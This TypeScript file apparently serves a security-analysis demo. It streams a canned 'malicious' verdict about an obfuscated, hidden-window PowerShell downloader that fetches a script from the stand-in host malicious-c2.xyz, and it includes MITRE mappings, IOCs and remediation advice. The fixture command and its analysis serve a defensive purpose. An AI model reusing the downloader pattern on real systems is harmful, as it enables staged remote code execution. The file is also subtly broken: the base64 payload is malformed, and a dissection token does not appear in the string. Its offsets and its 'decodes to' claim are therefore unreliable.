import type { Response } from 'express';
import type { AnalysisVerdict, PipelineStep } from './types.js';
import { endSse, initSse, writeSse } from './sse.js';

const PS_DOWNLOADER =
  'powershell -nop -w hidden -enc SQBmAEUAeAAgACgATgBlAHcALQBPAGIAagBlY3QgAE4ldC5XZWJDbGllbnQpLkRvd25sb2FkU3RyaW5nKCdodHRwOi8vbWFsaWNpb3VzLWMyLnh5ei9hLnBzMScp';

/** Baked malicious verdict aligned with cyphr/app demo scenario ps-downloader. */
export const MOCK_VERDICT: AnalysisVerdict = {
  verdict: 'malicious',
  confidence: 0.96,
  summary:
    'Hidden-window PowerShell with encoded payload that decodes to IEX + WebClient download from malicious-c2.xyz — classic staged execution.',
  language: 'powershell',
  mitre: [
    { tactic: 'Execution', technique: 'PowerShell', id: 'T1059.001' },
    { tactic: 'Command and Control', technique: 'Ingress Tool Transfer', id: 'T1105' },
  ],
  iocs: [
    {
      type: 'domain',
      value: 'malicious-c2.xyz',
      note: 'C2 host referenced in decoded DownloadString URI',
    },
    {
      type: 'url',
      value: 'http://malicious-c2.xyz/a.ps1',
      note: 'Remote script staged for in-memory execution',
    },
  ],
  priorSightings: [
    {
      host: 'WIN-FINANCE-07',
      timestamp: '2026-05-12T14:22:00Z',
      commandLine: PS_DOWNLOADER.slice(0, 48) + '…',
    },
    {
      host: 'WIN-HR-12',
      timestamp: '2026-05-18T09:41:00Z',
      commandLine: 'powershell -nop -w hidden -enc …',
    },
  ],
  recommendations: [
    'Block outbound HTTP to malicious-c2.xyz at the proxy.',
    'Isolate hosts WIN-FINANCE-07 and WIN-HR-12; hunt for sibling encoded commands.',
    'Disable or constrain PowerShell -enc / -EncodedCommand for non-admin roles.',
  ],
  dissection: [
    {
      token: 'powershell',
      start: 0,
      end: 10,
      note: 'Windows script host — common LOLBin carrier',
      severity: 'warn',
    },
    {
      token: '-nop',
      start: 11,
      end: 15,
      note: 'No profile — reduces forensic footprint',
      severity: 'warn',
    },
    {
      token: '-w hidden',
      start: 16,
      end: 25,
      note: 'Hidden window — conceals execution from the user',
      severity: 'danger',
    },
    {
      token: '-enc',
      start: 26,
      end: 30,
      note: 'EncodedCommand obfuscation — payload not visible on the CLI',
      severity: 'danger',
    },
    {
      token: 'bWFsaWNpb3Vz',
      start: PS_DOWNLOADER.indexOf('bWFsaWNpb3Vz'),
      end: PS_DOWNLOADER.indexOf('bWFsaWNpb3Vz') + 'bWFsaWNpb3Vz'.length,
      note: 'Base64 segment decodes to malicious-c2.xyz — external script staging',
      severity: 'danger',
    },
  ],
};

function delay(ms: number): Promise<void> {
  return new Promise((resolve) => setTimeout(resolve, ms));
}

export async function streamMockAnalysis(res: Response): Promise<void> {
  initSse(res);

  const sightingCount = MOCK_VERDICT.priorSightings.length;
  const huntDone =
    sightingCount > 0
      ? `${sightingCount} prior sighting${sightingCount === 1 ? '' : 's'}`
      : 'no prior sightings';

  const sequence: Array<{ step: PipelineStep; pauseMs: number }> = [
    {
      step: { name: 'classify', status: 'running', detail: 'running…' },
      pauseMs: 400,
    },
    {
      step: {
        name: 'classify',
        status: 'done',
        detail: `ok ${MOCK_VERDICT.language}`,
        durationMs: 820,
      },
      pauseMs: 200,
    },
    {
      step: { name: 'hunt', status: 'running', detail: 'querying ES|QL…' },
      pauseMs: 450,
    },
    {
      step: { name: 'hunt', status: 'done', detail: huntDone, durationMs: 1240 },
      pauseMs: 200,
    },
    {
      step: { name: 'verdict', status: 'running', detail: 'synthesizing…' },
      pauseMs: 350,
    },
    {
      step: {
        name: 'verdict',
        status: 'done',
        detail: MOCK_VERDICT.verdict,
        durationMs: 640,
      },
      pauseMs: 150,
    },
  ];

  try {
    for (const { step, pauseMs } of sequence) {
      writeSse(res, { type: 'step', step });
      await delay(pauseMs);
    }

    writeSse(res, { type: 'verdict', verdict: MOCK_VERDICT });
    writeSse(res, { type: 'done' });
    endSse(res);
  } catch (err) {
    const message = err instanceof Error ? err.message : 'Mock stream failed';
    writeSse(res, { type: 'error', message });
    endSse(res);
  }
}
